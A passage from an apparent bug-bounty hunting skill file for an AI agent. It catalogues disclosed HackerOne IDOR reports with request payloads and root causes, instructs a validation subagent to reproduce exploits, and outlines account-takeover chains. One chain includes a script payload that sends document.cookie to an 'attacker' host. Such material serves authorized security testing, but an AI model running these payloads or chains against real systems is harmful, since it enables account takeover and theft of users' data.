43. **Acronis — IDOR in backup recovery functionality (backup takeover)** (H1 #1901713 · [https://hackerone.com/reports/1901713](https://hackerone.com/reports/1901713))
    - Subclass: IDOR in backup recovery functionality (backup takeover)
    - Payload: POST /bc/api/ams/recovery/plan_operations/run with a X-Apigw-Session of another organization
    - Root cause: Missing authorization check on the organization/session used for a recovery operation, taking over another user's backup
    - Year: 2023

44. **Veris — Critical IDOR any Parent selection when creating Venue** (H1 #120312 · [https://hackerone.com/reports/120312](https://hackerone.com/reports/120312))
    - Subclass: Critical IDOR any Parent selection when creating Venue
    - Payload: POST create-venue request with the parent parameter changed to any target parent id
    - Root cause: Missing authorization check on the parent parameter, allows associating a venue with another organization's parent
    - Year: 2016

45. **Eternal — treat subscriptions** (H1 #313050 · [https://hackerone.com/reports/313050](https://hackerone.com/reports/313050))
    - Subclass: treat subscriptions
    - Payload: POST /php/filter_user_tab_content.php user_id=<victim_id>&tab=treat_subscription&order_history_offset=0&order_history_limit=20
    - Root cause: Missing authorization check verifying requesting user owns the target user_id's treat subscription
    - Year: 2018

46. **Omise — payment status** (H1 #1538669 · [https://hackerone.com/reports/1538669](https://hackerone.com/reports/1538669))
    - Subclass: payment status
    - Payload: GET /payments/paym_test_<victim-payment-id>/status
    - Root cause: Missing check that the payment id belongs to the authenticated account
    - Year: 2022

47. **U.S. Department of Defense — document download** (H1 #1626508 · [https://hackerone.com/reports/1626508](https://hackerone.com/reports/1626508))
    - Subclass: document download
    - Payload: https://www.<host>/Download.aspx?id=4675
    - Root cause: Unauthenticated endpoint with no authorization/ownership check on the file id
    - Year: 2022

48. **Palo Alto Networks — update user preferences** (H1 #854290 · [https://hackerone.com/reports/854290](https://hackerone.com/reports/854290))
    - Subclass: update user preferences
    - Payload: PUT /api/v1/user/preferences/<victim-uuid>
    - Root cause: Missing authorization check that the requesting user owns the target UserUuid preferences resource
    - Year: 2020

49. **Shopify — shop info and staff names** (H1 #243943 · [https://hackerone.com/reports/243943](https://hackerone.com/reports/243943))
    - Subclass: shop info and staff names
    - Payload: https://partners.shopify.com/629528/stores/21360565
    - Root cause: Missing authorization check allowing Manage-apps-only member to view another shop's details and staff
    - Year: 2017

50. **Revive Adserver — banner deletion** (H1 #3401612 · [https://hackerone.com/reports/3401612](https://hackerone.com/reports/3401612))
    - Subclass: banner deletion
    - Payload: http://localhost:8080/www/admin/banner-delete.php?token=<token>&clientid=100&campaignid=100&bannerid=2001
    - Root cause: Missing banner-ownership validation inside the loop; only client/campaign access is checked
    - Year: 2025

51. **Veris — delete group** (H1 #120121 · [https://hackerone.com/reports/120121](https://hackerone.com/reports/120121))
    - Subclass: delete group
    - Payload: DELETE request with victim group_id
    - Root cause: Missing authorization check that the user belongs to/owns the target group
    - Year: 2016

52. **U.S. Department of Defense — meal card information** (H1 #389250 · [https://hackerone.com/reports/389250](https://hackerone.com/reports/389250))
    - Subclass: meal card information
    - Payload: <meal-card-lookup>.php <param>=<victim-card-id>
    - Root cause: No authorization check restricting access to other users' meal cards
    - Year: 2018

53. **Veris Steel company — terminal data set** (H1 #120291 · [https://hackerone.com/reports/120291](https://hackerone.com/reports/120291))
    - Subclass: terminal data set
    - Payload: PUT request with victim terminal/gatekeeper id
    - Root cause: Missing authorization check on the terminal id when setting terminal data
    - Year: 2016

54. **LinkedIn — delete featured media** (H1 #1608735 · [https://hackerone.com/reports/1608735](https://hackerone.com/reports/1608735))
    - Subclass: delete featured media
    - Payload: DELETE /voyager/api/voyagerIdentityDashProfileTreasuryMedia/urn:li:fsd_profileTreasuryMedia:(<ImageId>,<ProfileId>)
    - Root cause: Missing authorization check that the user owns the featured media/profile being deleted
    - Year: 2022

55. **HackerOne — LLM conversation deletion** (H1 #2218334 · [https://hackerone.com/reports/2218334](https://hackerone.com/reports/2218334))
    - Subclass: LLM conversation deletion
    - Payload: DestroyLlmConversation {"llmConversationId":"<victim-id>"}
    - Root cause: Missing authorization check that the LLM conversation belongs to the caller
    - Year: 2023

56. **Veris — terminal data access** (H1 #120289 · [https://hackerone.com/reports/120289](https://hackerone.com/reports/120289))
    - Subclass: terminal data access
    - Payload: GET request with victim terminal/gatekeeper id
    - Root cause: Missing authorization check on the terminal id when fetching data
    - Year: 2016

57. **Exness — account stats tick** (H1 #1644436 · [https://hackerone.com/reports/1644436](https://hackerone.com/reports/1644436))
    - Subclass: account stats tick
    - Payload: GET https://my.exness.com/v3/personal_area/stats/equity?time_range=365&accounts=<victim-account>
    - Root cause: Missing authorization check that the accounts= parameter belongs to the requesting user
    - Year: 2022

58. **U.S. Department of Defense — appointment lookup/cancel** (H1 #230026 · [https://hackerone.com/reports/230026](https://hackerone.com/reports/230026))
    - Subclass: appointment lookup/cancel
    - Payload: https://<host>/appointment/lookup.aspx?a=f TbPin=<victim-confirmation-no>
    - Root cause: No rate/attempt limit or confirmation-number validation protecting the form
    - Year: 2017

59. **Phabricator — hidden slowvote** (H1 #661978 · [https://hackerone.com/reports/661978](https://hackerone.com/reports/661978))
    - Subclass: hidden slowvote
    - Payload: POST /api/slowvote.info params[poll_id]=<target-poll-id>
    - Root cause: API does not enforce the viewing permission on the poll_id when reading slowvote
    - Year: 2019

60. **MTN Group — update user profile** (H1 #1714638 · [https://hackerone.com/reports/1714638](https://hackerone.com/reports/1714638))
    - Subclass: update user profile
    - Payload: POST /app/updateUser body "id":"<victim-id>","email":"<victim-email>"
    - Root cause: Missing authorization check on the user id when updating a profile
    - Year: 2022

61. **U.S. Department of Defense — profile edit / account takeover** (H1 #1687415 · [https://hackerone.com/reports/1687415](https://hackerone.com/reports/1687415))
    - Subclass: profile edit / account takeover
    - Payload: POST /<host>/EditUserProfile/Save userId=<victim-id>
    - Root cause: Missing authorization check on the userId parameter allowing modifying another user's account
    - Year: 2022

62. **OpenMage — edit address** (H1 #1085743 · [https://hackerone.com/reports/1085743](https://hackerone.com/reports/1085743))
    - Subclass: edit address
    - Payload: POST edit-address with victim address id in path/headers
    - Root cause: Missing ownership check on the address id; editing victim address creates/hijacks entry
    - Year: 2021

63. **U.S. Department of Defense — vendor contact PII disclosure** (H1 #1690044 · [https://hackerone.com/reports/1690044](https://hackerone.com/reports/1690044))
    - Subclass: vendor contact PII disclosure
    - Payload: POST /<host>/Vendor/Company/Contacts/SavePOC VendorId=<victim-id>
    - Root cause: Missing authorization check on the VendorId parameter while saving POC data
    - Year: 2022

64. **U.S. Department of Defense — delete saved project** (H1 #800608 · [https://hackerone.com/reports/800608](https://hackerone.com/reports/800608))
    - Subclass: delete saved project
    - Payload: GET https://<host>/<path>?<searchId>=<victim-search-id>
    - Root cause: Missing ownership check on the search id when deleting saved searches
    - Year: 2020

65. **Veris Steel company — create rule for group/venue** (H1 #120318 · [https://hackerone.com/reports/120318](https://hackerone.com/reports/120318))
    - Subclass: create rule for group/venue
    - Payload: create-rule request with victim group_id and venue_id
    - Root cause: Missing authorization check on the target group_id and venue_id when creating a rule
    - Year: 2016

66. **X (Twitter) — access deleted direct messages** (H1 #52646 · [https://hackerone.com/reports/52646](https://hackerone.com/reports/52646))
    - Subclass: access deleted direct messages
    - Payload: GET https://api.twitter.com/1.1/direct_messages/show.json?id=<DM-id>
    - Root cause: Missing authorization/deletion check so a deleted DM is still retrievable via id
    - Year: 2015

67. **HackerOne — IDOR_AddTagToAssets (b64 AsmTag tagId)** (H1 #2633771 · [https://hackerone.com/reports/2633771](https://hackerone.com/reports/2633771))
    - Subclass: IDOR_AddTagToAssets (b64 AsmTag tagId)
    - Payload: tagId decoded gid://hackerone/AsmTag/4979xxxx then swapped to victim AsmTag id in graphql AddTagToAssets
    - Root cause: missing authorization check that the AddTag AsmTag belongs to requesting account, only existence-validated; victim custom tags disclosed
    - Year: 2024

68. **Nextcloud — disable/unshare via share-id** (H1 #153905 · [https://hackerone.com/reports/153905](https://hackerone.com/reports/153905))
    - Subclass: disable/unshare via share-id
    - Payload: DELETE /ocs/v2.php/apps/files_sharing/api/v1/shares/[victim-share-id] (share id swapped to victims)
    - Root cause: missing authorization check that requester owns the share-id when calling DELETE disable sharing
    - Year: 2016

69. **Acronis — price manipulation during checkout** (H1 #1403176 · [https://hackerone.com/reports/1403176](https://hackerone.com/reports/1403176))
    - Subclass: price manipulation during checkout
    - Payload: POST buy request with product price parameter rewritten to lower amount forwarded
    - Root cause: missing server-side validation that submitted price equals catalog price (client-controlled price)
    - Year: 2021

70. **IRCCloud — IDOR profile image id (exif geolocation not stripped)** (H1 #906907 · [https://hackerone.com/reports/906907](https://hackerone.com/reports/906907))
    - Subclass: IDOR profile image id (exif geolocation not stripped)
    - Payload: GET profile image url with id swapped to another accounts picture
    - Root cause: missing authorization check on image id during fetch; uploaded images do not strip exif gps
    - Year: 2020

71. **CS.MONEY — IDOR 3d.cs.money /sync via steamid** (H1 #990878 · [https://hackerone.com/reports/990878](https://hackerone.com/reports/990878))
    - Subclass: IDOR 3d.cs.money /sync via steamid
    - Payload: POST /sync with cookie steamid=[victim steamID]
    - Root cause: missing authorization check that steamid cookie matches session, allowing victim build edits
    - Year: 2020

72. **Reddit — coin purchase via wrong order_id (pay less)** (H1 #1213765 · [https://hackerone.com/reports/1213765](https://hackerone.com/reports/1213765))
    - Subclass: coin purchase via wrong order_id (pay less)
    - Payload: POST oauth.reddit.com/api/v2/gold/paypal/__create_coin_purchase_order coins=1100&pennies=399 returned order_id replaced with one from cheapest pack
    - Root cause: server lacks binding between requested package and returned order_id, price spoofed
    - Year: 2021

73. **Valve/Steam — workshop comment restriction bypass** (H1 #365504 · [https://hackerone.com/reports/365504](https://hackerone.com/reports/365504))
    - Subclass: workshop comment restriction bypass
    - Payload: POST comment on artwork, changed contributor id / file id or app id to workshop item (extended_data)
    - Root cause: missing authorization check that account owns the game before posting workshop comment
    - Year: 2018

74. **GSA VDP — scorecard access by name** (H1 #1472721 · [https://hackerone.com/reports/1472721](https://hackerone.com/reports/1472721))
    - Subclass: scorecard access by name
    - Payload: GET/EDIT https://demo.sftool.gov/TwsHome/ScorecardManage/[victim-scorecard-name]
    - Root cause: missing authorization check on scorecard name; any user can read/edit/download
    - Year: 2022

75. **Affirm — IDOR view order info** (H1 #1323406 · [https://hackerone.com/reports/1323406](https://hackerone.com/reports/1323406))
    - Subclass: IDOR view order info
    - Payload: POST with checkout_ari=YYYYYYYYYYY changed to victim checkout_ari
    - Root cause: missing authorization check that order belongs to requesting user
    - Year: 2021

76. **Zomato — IDOR gold subscription details** (H1 #344145 · [https://hackerone.com/reports/344145](https://hackerone.com/reports/344145))
    - Subclass: IDOR gold subscription details
    - Payload: GET https://www.zomato.com/gold/payment-success?subscription_id=[victim]&user_id=[victim]
    - Root cause: missing authorization check on subscription_id/user_id revealing membership + validity
    - Year: 2018

77. **GitLab — IDOR ML model registry** (H1 #2528293 · [https://hackerone.com/reports/2528293](https://hackerone.com/reports/2528293))
    - Subclass: IDOR ML model registry
    - Payload: POST /api/graphql getModel id=gid://gitlab/Ml::Model/1000401... (private model)
    - Root cause: missing authorization in mlModel resolver that model id accessible to the project
    - Year: 2024

78. **MTN Group — IDOR profile update (id/email)** (H1 #1698006 · [https://hackerone.com/reports/1698006](https://hackerone.com/reports/1698006))
    - Subclass: IDOR profile update (id/email)
    - Payload: POST /app/dashboardData and userProfile with victim id + email in request body
    - Root cause: missing authorization check between session and id/email when updating profile
    - Year: 2022

79. **WakaTime — IDOR users api by any id** (H1 #2524562 · [https://hackerone.com/reports/2524562](https://hackerone.com/reports/2524562))
    - Subclass: IDOR users api by any id
    - Payload: GET /api/v1/users/@hasn0xxxx instead of /current (any user id/username)
    - Root cause: missing authorization restriction on path id; public user id reveals users information
    - Year: 2024

80. **Semrush — unauthenticated API query (no API key)** (H1 #284963 · [https://hackerone.com/reports/284963](https://hackerone.com/reports/284963))
    - Subclass: unauthenticated API query (no API key)
    - Payload: GET http://uk.api.semrush.com/?action=report&type=domain_rank&domain=victim.com without api key
    - Root cause: missing api key auth; subdomains do not require/verify the API key, anonymous domain rank
    - Year: 2017

81. **Nextcloud — unsubscribe newsletter by knowing email** (H1 #230328 · [https://hackerone.com/reports/230328](https://hackerone.com/reports/230328))
    - Subclass: unsubscribe newsletter by knowing email
    - Payload: GET https://newsletter.nextcloud.com/?p=unsubscribe&id=1 providing victim email address
    - Root cause: missing ownership/CAPTCHA confirmation when unsubscribing an email address
    - Year: 2017

82. **Trint — IDOR rename shared file** (H1 #547663 · [https://hackerone.com/reports/547663](https://hackerone.com/reports/547663))
    - Subclass: IDOR rename shared file
    - Payload: POST / mutation updateTranscriptMeta with transcriptId=sharedTrant file (swapped to other transcript)
    - Root cause: missing authorization check that user has write/rename right on that transcriptId
    - Year: 2019

83. **Automattic/CrowdSignal — IDOR invite-user id -> account takeover** (H1 #915114 · [https://hackerone.com/reports/915114](https://hackerone.com/reports/915114))
    - Subclass: IDOR invite-user id -> account takeover
    - Payload: GET /users/invite-user.php?id=19920465 substituted to victim id
    - Root cause: missing authorization check on the id endpoint; Update Permissions logs into victim account
    - Year: 2020

84. **HackerOne — IDOR external_users delete** (H1 #46397 · [https://hackerone.com/reports/46397](https://hackerone.com/reports/46397))
    - Subclass: IDOR external_users delete
    - Payload: DELETE /reports/[report_id]/external_users/[user_id] arbitrary user
    - Root cause: missing authorization check that removed user was actually a participant of the report
    - Year: 2015

85. **Veris — IDOR venue id** (H1 #120305 · [https://hackerone.com/reports/120305](https://hackerone.com/reports/120305))
    - Subclass: IDOR venue id
    - Payload: GET https://.... since /.../venue_id=[victim venue id]
    - Root cause: missing authorization check on venue_id, exposing any org venue data
    - Year: 2016

86. **U.S. Dept of Defense — IDOR modify demographics** (H1 #2586662 · [https://hackerone.com/reports/2586662](https://hackerone.com/reports/2586662))
    - Subclass: IDOR modify demographics
    - Payload: POST /JOINOnline/Board/SubmitDoc with Id field 1328 changed to 1327 oracle user
    - Root cause: missing authorization check on the Form Id param tied to account
    - Year: 2024

87. **Shopify/Stocky — IDOR change low stock columns** (H1 #853130 · [https://hackerone.com/reports/853130](https://hackerone.com/reports/853130))
    - Subclass: IDOR change low stock columns
    - Payload: POST /settings_for_low_stock_variants/111112 swapped to 111111 for the victim store
    - Root cause: missing authorization check that settings id belongs to the user store
    - Year: 2020

88. **BCM — IDOR download any attachment** (H1 #668439 · [https://hackerone.com/reports/668439](https://hackerone.com/reports/668439))
    - Subclass: IDOR download any attachment
    - Payload: GET /attachments/938540538 to 359912920 without Authorization header
    - Root cause: missing authorization header check on attachment download endpoint, id guessable
    - Year: 2019

89. **Dept of Defense — Update profile IDOR - PII (email/name) leak** (H1 #2586584 · [https://hackerone.com/reports/2586584](https://hackerone.com/reports/2586584))
    - Subclass: Update profile IDOR - PII (email/name) leak
    - Payload: /JOINOnline/UpdateProfile/{victim-user-id}
    - Root cause: No authorization check binding the authenticated session to the user-id in the URL before returning/updating profile data.
    - Year: 2024

90. **Zomato — remove-active-photo handler IDOR (delete store photo)** (H1 #404797 · [https://hackerone.com/reports/404797](https://hackerone.com/reports/404797))
    - Subclass: remove-active-photo handler IDOR (delete store photo)
    - Payload: /php/client_manage_handler?res_id={victim-store-id}&photo_ids={victim-photo-id}&case=remove-active-photo
    - Root cause: Server only verifies the logged-in user has rights on res_id but does not check that the res_id owns the photo_id before deleting.
    - Year: 2018

91. **GitLab — status check responses IDOR (leak any status check config)** (H1 #1372216 · [https://hackerone.com/reports/1372216](https://hackerone.com/reports/1372216))
    - Subclass: status check responses IDOR (leak any status check config)
    - Payload: POST /projects/{victim-project-id}/merge_requests/{iid}/status_check_responses with external_status_check_id={victim-status-check-id}
    - Root cause: external_status_check_id is read without verifying the requester has access to that status check/project - no authorization on the parameter.
    - Year: 2021

92. **MTN Group — MTN offer card/SMS text tampering (no auth)** (H1 #2322663 · [https://hackerone.com/reports/2322663](https://hackerone.com/reports/2322663))
    - Subclass: MTN offer card/SMS text tampering (no auth)
    - Payload: modified offer card title/body (none with numeric id)
    - Root cause: No authentication/authorization check and no server-side input validation of the offer SMS text.
    - Year: 2024

93. **Automattic — plan purchase via currency manipulation** (H1 #1679276 · [https://hackerone.com/reports/1679276](https://hackerone.com/reports/1679276))
    - Subclass: plan purchase via currency manipulation
    - Payload: /orders/new?p=214&cur=usd
    - Root cause: Server trusts client-supplied currency parameter without server-side conversion/validation that cur matches plan currency.
    - Year: 2022

94. **GSA — quizzes CSV download IDOR** (H1 #1118638 · [https://hackerone.com/reports/1118638](https://hackerone.com/reports/1118638))
    - Subclass: quizzes CSV download IDOR
    - Payload: /reports/quizzes-taken-by-user.csv/{victim-user-id} (1226356)
    - Root cause: No authorization check on USERID path parameter; any user can export another user's quiz results CSV.
    - Year: 2021

95. **Automattic — media_code IDOR in survey question** (H1 #915133 · [https://hackerone.com/reports/915133](https://hackerone.com/reports/915133))
    - Subclass: media_code IDOR in survey question
    - Payload: media_code={victim-media-id} in question Save request
    - Root cause: No ownership check that the referenced media belongs to the current user's survey/question before attaching it.
    - Year: 2020

96. **WakaTime — confirm_email account creation/bypass** (H1 #244636 · [https://hackerone.com/reports/244636](https://hackerone.com/reports/244636))
    - Subclass: confirm_email account creation/bypass
    - Payload: {"email":"{different-email}"} + /confirm_email/{token}
    - Root cause: Does not bind the email-verification to the originating account; accepts arbitrary email in request to authorize accounts.
    - Year: 2017

97. **Vimeo — forum comment edit/post as another user** (H1 #52176 · [https://hackerone.com/reports/52176](https://hackerone.com/reports/52176))
    - Subclass: forum comment edit/post as another user
    - Payload: comment_id={victim-comment-id} (13010972); POST /121947416
    - Root cause: No authorization check that the comment_id being edited/posted belongs to the logged-in user.
    - Year: 2015

98. **HackerOne — private report leak via /bugs.json** (H1 #2487889 · [https://hackerone.com/reports/2487889](https://hackerone.com/reports/2487889))
    - Subclass: private report leak via /bugs.json
    - Payload: POST /bugs.json text_query=1&organization_id={victim-organization-id} (58579)
    - Root cause: organization_id not validated against the requester's access; any user can query any organization's private reports.
    - Year: 2024

99. **MTN Group — team member removal IDOR (third-party teams)** (H1 #1448550 · [https://hackerone.com/reports/1448550](https://hackerone.com/reports/1448550))
    - Subclass: team member removal IDOR (third-party teams)
    - Payload: team_id={victim-team-id}&user_id={victim-user-id}
    - Root cause: No authorization check that the requester belongs to / is an owner of team_id before removing the user_id.
    - Year: 2022

100. **Enter — delete wallet share IDOR** (H1 #85720 · [https://hackerone.com/reports/85720](https://hackerone.com/reports/85720))
    - Subclass: delete wallet share IDOR
    - Payload: POST /dashboard/account/{accountID}/sharing/delete bankUserId={victim-bank-user-id}
    - Root cause: Server does not verify the requester is the wallet Owner before deleting a share.
    - Year: 2015

101. **Veris — delete rule IDOR** (H1 #120126 · [https://hackerone.com/reports/120126](https://hackerone.com/reports/120126))
    - Subclass: delete rule IDOR
    - Payload: DELETE .../{victim-rule-id}
    - Root cause: rule_id accepted without ownership/authorization check that the rule belongs to the user's organization.
    - Year: 2016

102. **Mozilla — account deletion via session mismatch** (H1 #3154983 · [https://hackerone.com/reports/3154983](https://hackerone.com/reports/3154983))
    - Subclass: account deletion via session mismatch
    - Payload: POST /v1/account/destroy {"email":"{victim-email}","authPW":"{victim-password-hash}"}
    - Root cause: Server does not verify the destroying session matches the account (email/authPW) being deleted.
    - Year: 2025

103. **Reverb — view unlisted product_bundle IDOR** (H1 #172545 · [https://hackerone.com/reports/172545](https://hackerone.com/reports/172545))
    - Subclass: view unlisted product_bundle IDOR
    - Payload: /api/listings/{victim-listing-id}/product_bundle (65905)
    - Root cause: product_bundle endpoint does not check the listing is published or owned by the requester before returning details.
    - Year: 2016

104. **Dept of Defense — delete profile picture IDOR** (H1 #2213900 · [https://hackerone.com/reports/2213900](https://hackerone.com/reports/2213900))
    - Subclass: delete profile picture IDOR
    - Payload: POST /AJAXUtilities.aspx strCall=DeleteProfilePicture&strUserId={victim-user-id}
    - Root cause: No authorization check; any authenticated user can delete another user's profile picture via strUserId.
    - Year: 2023

105. **MTN Group — profile update IDOR -> account takeover** (H1 #1272478 · [https://hackerone.com/reports/1272478](https://hackerone.com/reports/1272478))
    - Subclass: profile update IDOR -> account takeover
    - Payload: update request with /{victim-id} and changed username(email)
    - Root cause: No authorization check that the id in the update request is owned by the session, enabling username change and takeover.
    - Year: 2021

106. **Automattic — edit user blog/website IDOR** (H1 #974222 · [https://hackerone.com/reports/974222](https://hackerone.com/reports/974222))
    - Subclass: edit user blog/website IDOR
    - Payload: hidBlogID={victim-blog-id} in edit-user-profile Save
    - Root cause: No authorization check on hidBlogID before saving/editing another user's blog/website data.
    - Year: 2020

107. **Dept of Defense — attachment upload IDOR** (H1 #1196976 · [https://hackerone.com/reports/1196976](https://hackerone.com/reports/1196976))
    - Subclass: attachment upload IDOR
    - Payload: attachment upload with {media|itemId}={victim-user-id}
    - Root cause: No check that the target user/media id belongs to the current user before uploading the attachment.
    - Year: 2021

108. **U.S. Dept of State — permission user enumeration IDOR** (H1 #1848176 · [https://hackerone.com/reports/1848176](https://hackerone.com/reports/1848176))
    - Subclass: permission user enumeration IDOR
    - Payload: GET /api/v1/permission/user/{victim-user-id}/
    - Root cause: No authorization check; guest token can enumerate any user's info via USER_ID.
    - Year: 2023

109. **LinkedIn — delete skill assessment result IDOR** (H1 #1592587 · [https://hackerone.com/reports/1592587](https://hackerone.com/reports/1592587))
    - Subclass: delete skill assessment result IDOR
    - Payload: DELETE /voyager/api/voyagerAssessmentsDashSkillAssessmentAttemptReports/urn%3Ali%3Afsd_profile%3A{victim-profile-uuid}%2Curn%3Ali%3Askill%3A280%2C1
    - Root cause: No ownership check that the fsd_profile belongs to the session; victim profile uuid and brute-forced skill id are accepted for delete.
    - Year: 2022

110. **X Corp — add images/desc to another issue IDOR** (H1 #1096560 · [https://hackerone.com/reports/1096560](https://hackerone.com/reports/1096560))
    - Subclass: add images/desc to another issue IDOR
    - Payload: POST /issues {issue:{victim-issue-id},...} add image/title/description
    - Root cause: No authorization check on the target issue id before adding an image/description to it.
    - Year: 2021

111. **Twitter — IDOR delete/access group DM of departed member** (H1 #53858 · [https://hackerone.com/reports/53858](https://hackerone.com/reports/53858))
    - Subclass: IDOR delete/access group DM of departed member
    - Payload: mobile.twitter.com/a/messages/582225197727506432/delete
    - Root cause: missing check that user is still a member of the DM conversation before allowing message access/delete
    - Year: 2015

112. **Department of Defense — IDOR view/edit other users SAAR** (H1 #2967032 · [https://hackerone.com/reports/2967032](https://hackerone.com/reports/2967032))
    - Subclass: IDOR view/edit other users SAAR
    - Payload: saarnId parameter swapped to another users SAAR id
    - Root cause: missing authorization/permission check that the SAAR belongs to the requesting user
    - Year: 2025

113. **HackerOne — IDOR delete any campaigns** (H1 #1969141 · [https://hackerone.com/reports/1969141](https://hackerone.com/reports/1969141))
    - Subclass: IDOR delete any campaigns
    - Payload: campaign_id base64 swapped to another programs Campaign id
    - Root cause: missing authorization check that the campaign belongs to the requesting team
    - Year: 2023

114. **Automattic — IDOR reply to other students private thread** (H1 #1592596 · [https://hackerone.com/reports/1592596](https://hackerone.com/reports/1592596))
    - Subclass: IDOR reply to other students private thread
    - Payload: thread numeric ID changed to another students thread
    - Root cause: missing authorization check that the message thread belongs to the student
    - Year: 2022

115. **Semrush — IDOR enroll victim into course** (H1 #783708 · [https://hackerone.com/reports/783708](https://hackerone.com/reports/783708))
    - Subclass: IDOR enroll victim into course
    - Payload: POST /academy/courses/userEnroll userId swapped to victims user id
    - Root cause: missing server check that the userId belongs to the requesting user
    - Year: 2020

116. **Semrush — IDOR read calendar GA status** (H1 #797685 · [https://hackerone.com/reports/797685](https://hackerone.com/reports/797685))
    - Subclass: IDOR read calendar GA status
    - Payload: calendar_id parameter swapped to a victim calendar
    - Root cause: missing check that the requesting user owns or was invited to the calendar
    - Year: 2020

117. **Veris — IDOR read rules of any organization** (H1 #120314 · [https://hackerone.com/reports/120314](https://hackerone.com/reports/120314))
    - Subclass: IDOR read rules of any organization
    - Payload: GET request changing the venue id to another organization
    - Root cause: missing authorization check on the venue id
    - Year: 2016

118. **Reddit — IDOR access mod logs of any subreddit** (H1 #1658418 · [https://hackerone.com/reports/1658418](https://hackerone.com/reports/1658418))
    - Subclass: IDOR access mod logs of any subreddit
    - Payload: subredditName variable changed to target subreddit at gql.reddit.com
    - Root cause: missing check that the requester is a moderator of the subreddit
    - Year: 2022

119. **Reddit — IDOR reveal hidden achievement badges** (H1 #2618486 · [https://hackerone.com/reports/2618486](https://hackerone.com/reports/2618486))
    - Subclass: IDOR reveal hidden achievement badges
    - Payload: badge numeric id changed in preview/user/username/achievement URL
    - Root cause: missing check that the requester is authorized to view the unpinned badge
    - Year: 2024

120. **Veris — IDOR delete any terminal/gatekeeper** (H1 #120288 · [https://hackerone.com/reports/120288](https://hackerone.com/reports/120288))
    - Subclass: IDOR delete any terminal/gatekeeper
    - Payload: changing the id to another organizations terminal id
    - Root cause: missing authorization check on the terminal/gatekeeper id
    - Year: 2016

121. **Department of Defense — IDOR unauthorized scrape via UID** (H1 #1048540 · [https://hackerone.com/reports/1048540](https://hackerone.com/reports/1048540))
    - Subclass: IDOR unauthorized scrape via UID
    - Payload: UID parameter iterated with sequential numeric ids on user operations endpoint
    - Root cause: missing validation that the caller has permission for the UID entered
    - Year: 2020

122. **Nextcloud — IDOR access deleted/other users photos via direct URL** (H1 #3518758 · [https://hackerone.com/reports/3518758](https://hackerone.com/reports/3518758))
    - Subclass: IDOR access deleted/other users photos via direct URL
    - Payload: remote.php/dav/photos/user_email/albums/album_name/photo_id direct URL with victim data
    - Root cause: missing authorization check that the logged in user owns/accesses the photo
    - Year: 2026

123. **Department of Defense — IDOR account takeover via recovery email** (H1 #847452 · [https://hackerone.com/reports/847452](https://hackerone.com/reports/847452))
    - Subclass: IDOR account takeover via recovery email
    - Payload: POST /self changing userName/originalEmail/Email/RecoveryEmail to victims values
    - Root cause: missing authorization check that the account fields modified belong to the caller
    - Year: 2020

124. **Department of Defense — IDOR change profile picture of any user** (H1 #741683 · [https://hackerone.com/reports/741683](https://hackerone.com/reports/741683))
    - Subclass: IDOR change profile picture of any user
    - Payload: personId changed to another accounts account id
    - Root cause: missing authorization check that personId belongs to the current user
    - Year: 2019

125. **Bohemia Interactive — IDOR view other users order information** (H1 #287789 · [https://hackerone.com/reports/287789](https://hackerone.com/reports/287789))
    - Subclass: IDOR view other users order information
    - Payload: store.bistudio.com/order/[other order id]
    - Root cause: missing authorization check that order belongs to the logged in user
    - Year: 2017

126. **Automattic — IDOR change any users email account takeover** (H1 #950881 · [https://hackerone.com/reports/950881](https://hackerone.com/reports/950881))
    - Subclass: IDOR change any users email account takeover
    - Payload: id parameter changed to another users id in email change request
    - Root cause: missing authorization check on the id parameter
    - Year: 2020

127. **RGhost — IDOR edit/delete any users comment** (H1 #861849 · [https://hackerone.com/reports/861849](https://hackerone.com/reports/861849))
    - Subclass: IDOR edit/delete any users comment
    - Payload: comment id changed to another users comment id
    - Root cause: missing authorization check that the comment belongs to the user
    - Year: 2020

---

## Validation Subagent

Before logging a finding, spawn a dedicated subagent to independently confirm exploitability:

1. Pass all evidence (URL, parameters, request/response, payload) to the subagent.
2. The subagent must independently reproduce the PoC — not just restate the hypothesis.
3. If blind/OOB is required, the subagent must start an interactsh listener and demonstrate out-of-band callback before the finding is logged.
4. Only after validation succeeds, capture evidence, assign severity, and log the finding.

This gate prevents false positives, hallucinated impact, and non-reproducible findings from entering the report.

## Related Skills & Chains

### Senior IDOR → state-change exploitation chains

Standalone IDOR gets paid at Low-Medium for cross-tenant *read*. The real money is in chaining IDOR to a *state-change* primitive that doesn't normally permit cross-tenant action — turning "I can see victim's data" into "I own victim's account". The six chains below are the highest-paying IDOR compositions on modern bug-bounty programs.

### Chain 1 — IDOR on `/api/users/{id}/email` + Missing Re-Auth → Password Reset → ATO

- **A.** Confirm IDOR on the email-change endpoint — request `PUT /api/users/{victim_id}/email {"email":"attacker@evil"}` from attacker's session; server changes the victim's email without ownership check.
- **B.** Hit the password-reset flow on the victim's account — server emails reset link to the **new** email (attacker's).
- **C.** Open reset link, set new password, log in as victim.
- **Impact:** Silent ATO — victim sees no email change notification because the change happens via API not via the user-facing "change email" UI which has its own audit log.
- **Real shape:** Classic ATO pattern across many SaaS bug-bounty disclosures 2018-2024. Cross-refs `hunt-ato` Path 2 (email change without re-auth).

### Chain 2 — IDOR on File-Download + Filename-Controlled `Content-Disposition` → Reflected-XSS-Via-Download → Session Theft

- **A.** IDOR on `/api/files/{id}/download` returns any user's file given the ID.
- **B.** The download endpoint sets `Content-Disposition: attachment; filename="<user-supplied-filename>"` without sanitising newlines or quotes — attacker uploads a file with filename `"; <script>fetch('https://attacker/x?c='+document.cookie)</script>; foo.txt`.
- **C.** Victim navigates to download → browser interprets the injected script in the response header context as HTML → JS runs same-origin → cookie/token exfil.
- **Impact:** ATO via IDOR + filename-controlled response header — neither primitive alone is critical; the chain is.
- **Real shape:** Multiple disclosed cases involving Office 365 SharePoint download endpoints, GitLab attachment downloads, SaaS export endpoints. Pairs with `hunt-xss` Chain 1 (response-header XSS class).

### Chain 3 — IDOR via GraphQL `node(id:)` GID + Relay Relation Traversal → Cross-Tenant Mass Data Extraction

- **A.** Target uses GraphQL with Relay-style global IDs (`gid://shopify/Customer/<n>` or base64-encoded `type:id` patterns).
- **B.** `node(id:"<victim_gid>") { ... on Customer { email orders { totalPrice paymentMethods { cardLast4 } } } }` — the top-level `node()` resolver auths the requester, but nested relations don't re-check ownership against the resolved Customer.
- **C.** Iterate IDs (decoding base64 to extract numeric, incrementing) to exfil emails, order totals, payment methods across the entire customer base.
- **Impact:** Mass cross-tenant PII / financial data extraction. Single bug, full database.
